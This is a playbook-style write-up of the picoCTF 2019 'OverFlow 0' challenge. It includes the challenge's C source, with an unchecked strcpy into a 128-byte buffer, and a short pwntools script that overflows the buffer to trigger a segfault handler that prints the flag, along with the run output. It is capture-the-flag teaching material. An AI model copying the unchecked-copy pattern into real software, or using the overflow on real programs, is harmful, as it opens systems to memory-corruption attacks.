# OverFlow 0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F196090F634D36D6`
> Repository: Dvd848/CTFs
> Original path: 2019_picoCTF/OverFlow_0.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/OverFlow_0.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF
**Difficulty:** 

## Description

This should be easy. Overflow the correct buffer in this program and get a flag.

## Concept

This should be easy. Overflow the correct buffer in this program and get a flag.

## Objective

Reproduce the documented solution for OverFlow 0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:

## Tools

python, pwntools, file

## Phases

### analysis: Description:

This should be easy. Overflow the correct buffer in this program and get a flag.

```c
#include 
#include 
#include 
#include 

#define FLAGSIZE_MAX 64

char flag[FLAGSIZE_MAX];

void sigsegv_handler(int sig) {
  fprintf(stderr, "%s\n", flag);
  fflush(stderr);
  exit(1);
}

void vuln(char *input){
  char buf[128];
  strcpy(buf, input);
}

int main(int argc, char **argv){
  
  FILE *f = fopen("flag.txt","r");
  if (f == NULL) {
    printf("Flag File is Missing. Problem is Misconfigured, please contact an Admin if you are running this on the shell server.\n");
    exit(0);
  }
  fgets(flag,FLAGSIZE_MAX,f);
  signal(SIGSEGV, sigsegv_handler);
  
  gid_t gid = getegid();
  setresgid(gid, gid, gid);
  
  if (argc > 1) {
    vuln(argv[1]);
    printf("You entered: %s", argv[1]);
  }
  else
    printf("Please enter an argument next time\n");
  return 0;
}
```

### exploitation: Solution:

This challenge is similar to last year's buffer overflow 0. If we pass an argument longer than 128 bytes, we will overflow the local buffer in vuln. If the argument is long enough, we will cause a segmentation fault and trigger the sigsegv_handler, printing the flag. Output:

```python
# First, generate a pwntools template using:
# pwn template --host 2019shell1.picoctf.com --user dvdalt --path /problems/overflow-0_3_e217dae547cccbfeb9dbae42623404b7/vuln

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:    Partial RELRO
# Stack:    No canary found
# NX:       NX enabled
# PIE:      No PIE (0x8048000)

import os

if shell is not None:
    shell.set_working_directory(os.path.dirname(remote_path))

io = start(argv = [cyclic(200)])
flag = io.recvline()
log.success(flag)
```

**Expected:** root@kali:/media/sf_CTFs/pico/OverFlow_0# python exploit.py
[*] '/media/sf_CTFs/pico/OverFlow_0/vuln'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[+] Connecting to 2019shell1.picoctf.com on port 22: Done
[*] dvdalt@2019shell1.picoctf.com:
    Distro    Ubuntu 18.04
    OS:       linux
    Arch:     amd64
    Version:  4.15.0
    ASLR:     Enabled
[+] Opening new channel: 'pwd': Done
[+] Receiving all data: Done (13B)
[*] Closed SSH channel with 2019shell1.picoctf.com
[*] Working directory: '/tmp/tmp.lSY6SM2udh'
[+] Opening new channel: 'ln -s /home/dvdalt/* .': Done
[+] Receiving all data: Done (0B)
[*] Closed SSH channel with 2019shell1.picoctf.com
[*] Working directory: '/problems/overflow-0_3_e217dae547cccbfeb9dbae42623404b7'
[+] Starting remote process '/problems/overflow-0_3_e217dae547cccbfeb9dbae42623404b7/vuln' on 2019shell1.picoctf.com: pid 1788162
[+] <REDACTED_FLAG>

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_picoCTF/OverFlow_0.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/OverFlow_0.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
